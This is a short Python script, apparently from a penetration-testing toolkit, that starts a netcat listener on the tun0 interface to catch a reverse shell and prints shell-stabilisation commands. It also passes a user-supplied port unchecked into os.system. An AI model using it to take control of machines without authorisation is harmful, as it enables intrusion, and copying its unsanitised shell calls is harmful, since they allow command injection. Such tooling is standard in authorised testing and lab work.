#!/usr/bin/python3
# coding:UTF-8

# -------------------------------------------------------------------------------------
#                  PYTHON SCRIPT FILE FOR THE CREATION OF A REVERSE SHELL
#                       BY TERENCE BROADBENT BSc CYBER SECURITY
# -------------------------------------------------------------------------------------

# ------------------------------------------------------------------------------------- 
# AUTHOR  : Terence Broadbent                                                    
# CONTRACT: GitHub
# Version : 1.0                                                               
# Details : Load required imports.
# Modified: N/A
# -------------------------------------------------------------------------------------

import os
import sys
import requests
import linecache

from termcolor import colored

colour1 = 'green'
colour2 = 'yellow'
colour3 = 'blue'
colour4 = 'red'
colour5 = 'cyan'
colour6 = 'magenta'

Yellow  = '\\e[1;93m'
Green   = '\\e[0;32m'
Red     = '\\e[1;91m'
Reset   = '\\e[0m'

# -------------------------------------------------------------------------------------
# AUTHOR  : Terence Broadbent                                                    
# CONTRACT: GitHub                                                               
# Version : 1.0                                                               
# Details : Conduct simple and routine tests on any user supplied arguements.
# Modified: N/A                                                               
# -------------------------------------------------------------------------------------

if os.geteuid() != 0:
   print("\nPlease run this python script as root...")
   exit(True)

if len(sys.argv) < 2:
   port = "1234"
else:
   port = sys.argv[1]  

# -------------------------------------------------------------------------------------
# AUTHOR  : Terence Broadbent                                                    
# CONTRACT: GitHub                                                               
# Version : 1.0                                                               
# Details : Create application variables 
# Modified: N/A                                                               
# -------------------------------------------------------------------------------------

netWork = "tun0"
os.system("ip a s " + netWork + " | awk '/inet/ {print $2}' > localIP.tmp")
localIP, null = linecache.getline("localIP.tmp", 1).rstrip("\n").split("/")
localIP2 = localIP.ljust(15)
   
# -------------------------------------------------------------------------------------
# AUTHOR  : Terence Broadbent                                                    
# CONTRACT: GitHub                                                               
# Version : 1.0                                                               
# Details : Create listener.
# Modified: N/A                                                               
# -------------------------------------------------------------------------------------   

os.system("clear")
os.system("echo '" + Red + "'")
os.system("pyfiglet 'REVERSE SHELL'")
print ("\t\t\t\t\t\t\t\t" + localIP2)
os.system("echo '" + Reset + "'")

print (colored("\n\nUSE THE FOLLOWING COMMANDS TO STABALISE THE SHELL IF NECESSARY...\n",colour5))
print (colored("python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", colour1))
print (colored("Ctrl Z", colour1))
print (colored("stty raw -echo", colour1))
print (colored("fg", colour1))
print (colored("export TERM=xterm\n", colour1))

os.system("rlwrap nc -nvlp " + port + " ")